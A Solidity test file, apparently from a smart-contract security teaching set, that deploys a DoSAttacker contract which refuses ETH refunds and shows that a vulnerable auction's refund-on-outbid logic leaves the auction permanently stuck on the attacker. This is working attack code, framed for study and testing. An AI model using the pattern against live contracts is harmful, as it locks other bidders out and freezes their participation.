// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "remix_tests.sol";
import "../contracts/vulnerable/DenialOfServiceAuction.sol";

contract DoSAttacker {
    function attackBid(DenialOfServiceAuction auction) external payable {
        auction.bid{value: msg.value}();
    }
    // No receive() or fallback() -> rejects all ETH refunds
}

contract DenialOfServiceAuctionTest {
    DenialOfServiceAuction internal auction;
    DoSAttacker internal attacker;

    receive() external payable {}

    function beforeEach() public {
        auction = new DenialOfServiceAuction();
        attacker = new DoSAttacker();
    }

    /// #value: 6000000000000000000
    function testDoSLocksAuction() public payable {
        // 1. Legitimate bidder places first bid of 1 ETH
        auction.bid{value: 1 ether}();
        Assert.equal(auction.highestBidder(), address(this), "Test contract should be highest bidder");
        Assert.equal(auction.highestBid(), 1 ether, "Highest bid should be 1 ETH");

        // 2. Attacker outbids with 2 ETH (refunding 1 ETH to address(this) succeeds)
        attacker.attackBid{value: 2 ether}(auction);
        Assert.equal(auction.highestBidder(), address(attacker), "Attacker should now be highest bidder");
        Assert.equal(auction.highestBid(), 2 ether, "Highest bid should be 2 ETH");

        // 3. Legitimate user tries to outbid with 3 ETH -> reverts because attacker rejects ETH refund
        try auction.bid{value: 3 ether}() {
            Assert.ok(false, "Bid should have reverted due to DoS on refund");
        } catch Error(string memory reason) {
            Assert.equal(reason, "Refund failed", "Expected Refund failed revert");
        }

        // Auction remains permanently stuck on attacker
        Assert.equal(auction.highestBidder(), address(attacker), "Attacker remains stuck as highest bidder");
        Assert.equal(auction.highestBid(), 2 ether, "Highest bid remains stuck at 2 ETH");
    }
}
